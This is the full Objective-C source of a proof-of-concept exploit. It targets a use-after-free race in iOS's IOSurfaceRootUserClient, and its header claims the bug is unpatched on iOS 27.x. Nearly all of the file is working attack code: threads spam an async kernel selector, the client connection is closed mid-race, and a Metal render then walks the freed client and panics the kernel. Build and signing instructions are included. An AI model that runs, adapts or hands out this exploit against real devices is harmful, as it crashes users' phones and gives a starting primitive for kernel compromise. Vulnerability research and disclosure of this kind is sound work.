/*
 * IOSurfaceRootUserClient UAF kern panic PoC
 *
 * Confirmed unpatched: iOS 27.0.1 (24A446), iPhone 14 / A15 (T8110)
 * Also unpatched as of 27.3 (no diff seen in IOSurface kext).
 *
 * Panic: pc=lck_mtx_lock+0x14  far=[client+0xd8]+8  x0=*(freed_client+0xd8)
 *
 * Root cause
 * ----------
 * IOSurfaceRootUserClient::notify_surface (0xfffffff009c66018 on 24A446):
 *
 *   ldr  x0, [x0, #0xd8]       ; load mutex ptr from client object
 *   bl   lck_mtx_lock          ; crash: x0 = freed/uninitialized ptr → page fault at x0+8
 *
 * The client object is freed by IOServiceClose() while async sel17 worker threads still
 * hold a reference through the IOSurface notification list (root+0x188 linked list).
 * A Metal GPU render completion then fires the list-walk, calling notify_surface on the
 * freed client → use-after-free.
 *
 * Trigger sequence
 * ----------------
 * 1. Create an IOSurface.
 * 2. Open IOSurfaceRootUserClient.
 * 3. 16 threads spam sel17 (async struct method with the surface ID in struct[1]).
 * 4. IOServiceClose() while the 16 threads are still spinning.
 * 5. Metal render on the same IOSurface → AGX completion → walks root+0x188 list →
 *    notify_surface(freed_client) → panic.
 *
 * Build
 * -----
 *   xcrun -sdk iphoneos clang -O0 -framework Foundation -framework Metal \
 *         -framework IOSurface -framework IOKit -lc++ \
 *         -o poc poc.m
 *   codesign with com.apple.iokit.IOSurfaceFamily entitlement (see AGENTS.md)
 *
 * Runtime
 * -------
 *   ./poc [iterations]   default: 200 iterations, usually panics within 1-5
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
/* IOSurface.h is not public in the iPhoneOS SDK; use the private API loaded at runtime below */
#import <Metal/Metal.h>
#import <mach/mach.h>
#import <pthread.h>
#import <dlfcn.h>
#import <stdio.h>
#import <stdlib.h>
#import <unistd.h>



/* ---- IOSurface privates (loaded at runtime) ---- */
typedef void * IOSurfaceRef_;
static IOSurfaceRef_ (*pCreate)(CFDictionaryRef) = NULL;
static uint32_t     (*pGetID)(IOSurfaceRef_)     = NULL;

/* ---- constants ---- */
#define SEL_ASYNC_NOTIFY   17   /* IOSurfaceRootUserClient external method selector */
#define SPAM_THREADS       16   /* threads per iteration spamming sel17 */
#define WAKE_PORTS         64   /* pool of async reply ports */

/* ---- globals ---- */
static io_service_t  gSvc  = 0;
static io_connect_t  gConn = 0;        /* connection being raced */
static IOSurfaceRef_ gSurf = NULL;
static uint32_t      gSid  = 0;        /* IOSurface ID */

/* sel17 struct input: { 0, surfaceID, 0 } × 3 uint64 = 24 bytes */
static uint64_t gIn[3];

/* async reply port pool */
static mach_port_t gWake[WAKE_PORTS];
static int         gWakeN = 0;
static volatile int gWakeIdx = 0;

/* spam thread control */
static volatile int   gRun = 0;
static volatile unsigned long long gSent = 0;

/* ---- helpers ---- */
static double now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec + ts.tv_nsec * 1e-9;
}

/* drain all queued async replies so ports never fill up */
static void drainWakePorts(void) {
    struct { mach_msg_header_t h; uint8_t pad[256]; } m;
    for (int i = 0; i < gWakeN; i++) {
        for (;;) {
            if (mach_msg(&m.h, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                         sizeof(m), gWake[i], 0, MACH_PORT_NULL) != MACH_MSG_SUCCESS)
                break;
        }
    }
}

static int initWakePorts(int n) {
    for (int i = 0; i < n; i++) {
        mach_port_t p = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS)
            continue;
        mach_port_insert_right(mach_task_self(), p, p, MACH_MSG_TYPE_MAKE_SEND);
        gWake[gWakeN++] = p;
    }
    return gWakeN;
}

static mach_port_t wakeGet(void) {
    if (!gWakeN) return MACH_PORT_NULL;
    int i = __sync_fetch_and_add(&gWakeIdx, 1);
    return gWake[(unsigned)i % (unsigned)gWakeN];
}

/* ---- sel17 spam thread ---- */
static void *spamSel17(void *arg) {
    (void)arg;
    uint64_t ref = 0;
    while (gRun) {
        io_connect_t c = gConn;
        if (!c) break;
        mach_port_t wp = wakeGet();
        IOConnectCallAsyncMethod(c, SEL_ASYNC_NOTIFY, wp,
                                 &ref, 1,       /* async ref */
                                 NULL, 0,        /* no scalars */
                                 gIn, 24,        /* struct: {0, sid, 0} */
                                 NULL, NULL,
                                 NULL, NULL);
        __sync_fetch_and_add(&gSent, 1);
    }
    return NULL;
}

/* ---- Metal GPU trigger ---- */
static id<MTLDevice>       gDev = nil;
static id<MTLCommandQueue> gQ   = nil;
static id<MTLTexture>      gTex = nil;

static int initMetal(void) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;

    MTLTextureDescriptor *d =
        [MTLTextureDescriptor texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                                          width:64 height:64 mipmapped:NO];
    d.usage = MTLTextureUsageRenderTarget | MTLTextureUsageShaderRead;
    /* cast through void* because IOSurfaceRef is private on this SDK */
    gTex = [gDev newTextureWithDescriptor:d iosurface:(__bridge IOSurfaceRef)(__bridge id)gSurf plane:0];
    if (!gTex) return -2;

    gQ = [gDev newCommandQueue];
    return gQ ? 0 : -3;
}

/* One render: AGX completion fires the IOSurface notification broadcast (root+0x188 walk). */
static void gpuTick(void) {
    @autoreleasepool {
        MTLRenderPassDescriptor *rp = [MTLRenderPassDescriptor renderPassDescriptor];
        rp.colorAttachments[0].texture = gTex;
        rp.colorAttachments[0].loadAction  = MTLLoadActionClear;
        rp.colorAttachments[0].storeAction = MTLStoreActionStore;
        rp.colorAttachments[0].clearColor  = MTLClearColorMake(0, 0, 0, 1);
        id<MTLCommandBuffer> cb = [gQ commandBuffer];
        [[cb renderCommandEncoderWithDescriptor:rp] endEncoding];
        [cb commit];
        [cb waitUntilCompleted];
    }
}

/* ---- race iteration ---- */
static void raceOnce(int idx) {
    pthread_t th[SPAM_THREADS];

    /* open a fresh connection */
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) {
        printf("[%4d] open failed\n", idx);
        return;
    }

    gConn = c;
    gSent = 0;
    gRun  = 1;

    /* launch spam threads */
    for (int i = 0; i < SPAM_THREADS; i++)
        pthread_create(&th[i], NULL, spamSel17, NULL);

    /* jitter 150..2250 µs so the sel17 traffic fills the window at varying depths */
    usleep((useconds_t)(150 + (idx % 20) * 105));

    /* free the client while spam threads still hold it in the notify list */
    IOServiceClose(c);

    /* brief quiet: let the freed slot be claimed by the zone allocator */
    usleep(200);

    /* stop spam threads */
    gRun  = 0;
    gConn = 0;
    for (int i = 0; i < SPAM_THREADS; i++) pthread_detach(th[i]);

    drainWakePorts();

    /* GPU render: AGX completion → IOSurface broadcast → walks root+0x188 →
     * notify_surface(freed_client) → ldr x0,[freed+0xd8] → lck_mtx_lock(x0) →
     * CASA [x0+8] → page fault → panic                                            */
    gpuTick();

    printf("[%4d] sent=%llu\n", idx, (unsigned long long)gSent);
}

/* ---- main ---- */
int main(int argc, char *argv[]) {
    @autoreleasepool {

        int iterations = (argc > 1) ? atoi(argv[1]) : 200;

        /* load IOSurface privates */
        void *h = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
        pCreate = dlsym(h, "IOSurfaceCreate");
        pGetID  = dlsym(h, "IOSurfaceGetID");
        if (!pCreate || !pGetID) { fprintf(stderr, "IOSurface dlsym failed\n"); return 1; }

        /* create IOSurface */
        NSDictionary *props = @{
            @"IOSurfaceWidth":          @64,
            @"IOSurfaceHeight":         @64,
            @"IOSurfaceBytesPerElement":@4,
            @"IOSurfacePixelFormat":    @(0x42475241u),  /* BGRA */
        };
        gSurf = pCreate((__bridge CFDictionaryRef)props);
        if (!gSurf) { fprintf(stderr, "IOSurfaceCreate failed\n"); return 1; }
        gSid  = pGetID(gSurf);
        printf("surface id=0x%x\n", gSid);

        /* sel17 struct input: { 0, surfaceID, 0 } */
        gIn[0] = 0; gIn[1] = gSid; gIn[2] = 0;

        /* find IOSurfaceRootUserClient service */
        gSvc = IOServiceGetMatchingService(kIOMainPortDefault,
                                           IOServiceMatching("IOSurface"));
        if (!gSvc) { fprintf(stderr, "IOSurface service not found\n"); return 1; }

        /* init async reply ports */
        if (initWakePorts(WAKE_PORTS) < 1) { fprintf(stderr, "wake port alloc failed\n"); return 1; }

        /* init Metal */
        if (initMetal() < 0) { fprintf(stderr, "Metal init failed\n"); return 1; }

        printf("IOSurfaceRootUserClient UAF PoC — target: pc=lck_mtx_lock+0x14\n");
        printf("running %d iterations (panics within ~1-5 on 24A446)\n\n", iterations);

        for (int i = 0; i < iterations; i++) {
            raceOnce(i);
            usleep(2000);
        }

        printf("done — no panic triggered in %d iterations\n", iterations);
        return 0;
    }
}
